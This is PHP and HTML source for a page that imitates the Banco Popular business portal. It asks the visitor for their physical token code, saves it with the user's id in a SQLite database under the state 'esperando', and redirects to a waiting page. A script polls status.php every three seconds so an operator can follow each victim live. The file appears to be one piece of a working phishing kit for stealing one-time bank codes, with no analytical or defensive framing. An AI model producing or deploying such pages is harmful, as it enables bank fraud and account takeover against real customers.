<?php
$id = $_GET['id'] ?? null;
if (!$id) {
    die("ID de usuario no especificado");
}

$error = "";
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $token = trim($_POST['token'] ?? '');

    if ($token !== "") {
        try {
            $db = new PDO('sqlite:usuarios.db');
            $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

            $stmt = $db->prepare("UPDATE usuarios SET token = ?, estado = 'esperando' WHERE id = ?");
            $stmt->execute([$token, $id]);

            header("Location: esperando.php?id=" . urlencode($id));
            exit;
        } catch (PDOException $e) {
            $error = "Error al guardar token: " . $e->getMessage();
        }
    } else {
        $error = "Debes ingresar un código válido.";
    }
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Banco Popular - Validación de Token</title>
  <style>
    body {
      font-family: 'Segoe UI', sans-serif;
      margin: 0;
      padding: 0;
      background: white;
      color: #000;
      text-align: center;
    }

    .header {
      padding: 20px;
      text-align: left;
      font-size: 14px;
      margin-left: 20px;
    }

    .language {
      position: absolute;
      top: 20px;
      right: 30px;
      color: #00b300;
      font-size: 14px;
      cursor: pointer;
    }

    .logo {
      margin-top: 30px;
    }

    .logo img {
      height: 35px;
    }

    .container {
      max-width: 400px;
      margin: auto;
      padding: 40px 20px;
    }

    h2 {
      font-weight: normal;
      margin-bottom: 20px;
    }

    input[type="text"] {
      width: 100%;
      padding: 12px;
      font-size: 14px;
      border: 1px solid #ccc;
      border-radius: 4px;
      margin-bottom: 15px;
    }

    button {
      background-color: #165c63;
      color: white;
      border: none;
      padding: 12px 30px;
      font-size: 16px;
      border-radius: 4px;
      cursor: pointer;
      width: 100%;
    }

    .info-links {
      margin-top: 40px;
      font-size: 14px;
    }

    .info-links div {
      color: #00b300;
      margin-bottom: 5px;
      cursor: pointer;
    }

    .footer {
      margin-top: 40px;
      font-size: 13px;
      color: #555;
      padding: 0 10px;
    }

    .error {
      color: red;
      font-size: 14px;
      margin-bottom: 15px;
    }

    @media (max-width: 480px) {
      .header {
        font-size: 12px;
        margin-left: 10px;
        padding: 10px;
      }

      .language {
        top: 10px;
        right: 15px;
        font-size: 12px;
      }

      .logo {
        margin-top: 20px;
      }

      .container {
        padding: 20px 10px;
      }

      button {
        padding: 10px;
        font-size: 15px;
      }

      input[type="text"] {
        font-size: 13px;
      }

      .footer {
        font-size: 12px;
      }
    }
  </style>
</head>
<body>

  <div class="header">
    <span id="fecha-hora">Fecha Actual: -- | Hora Ingreso: --</span>
    <span id="ip">IP: --</span>
  </div>

  <div class="language">English</div>

  <div class="logo">
    <img src="logo.svg" alt="Banco Popular">
  </div>

  <div class="container">
    <h2>Iniciar sesión</h2>
    <?php if ($error): ?>
      <div class="error"><?php echo htmlspecialchars($error); ?></div>
    <?php endif; ?>
    <form method="POST">
      <p>Por favor ingrese su token físico</p>
      <input type="text" name="token" minlength="6" maxlength="8" pattern="[0-9]{6,8}" placeholder="" required>
      <button type="submit">Confirmar</button>
    </form>

    <div class="info-links">
      <div>Líneas de servicio al cliente Banca Empresarial ▼</div>
      <div>Defensor del Consumidor Financiero ▼</div>
    </div>

    <div class="footer">
      Operar con Portal Empresarial implica aceptar las<br>
      condiciones de seguridad en el uso de sus servicios
    </div>
  </div>

  <script>
    function actualizarFechaHora() {
      const ahora = new Date();
      const fecha = ahora.toISOString().split('T')[0].replace(/-/g, '/');
      const hora = ahora.toTimeString().split(' ')[0].slice(0, 5);
      document.getElementById('fecha-hora').textContent = `Fecha Actual: ${fecha} | Hora Ingreso: ${hora}`;
    }

    actualizarFechaHora();
    setInterval(actualizarFechaHora, 60000);

    fetch('https://api.ipify.org?format=json')
      .then(res => res.json())
      .then(data => {
        document.getElementById('ip').textContent = `IP: ${data.ip}`;
      })
      .catch(() => {
        document.getElementById('ip').textContent = 'IP: No disponible';
      });
  </script>
  <script>
    const idUsuario = "<?= htmlspecialchars($id) ?>";

    function enviarPing() {
        fetch("status.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ userId: idUsuario })
        });
    }

    setInterval(enviarPing, 3000);
    enviarPing();
  </script>
</body>
</html>
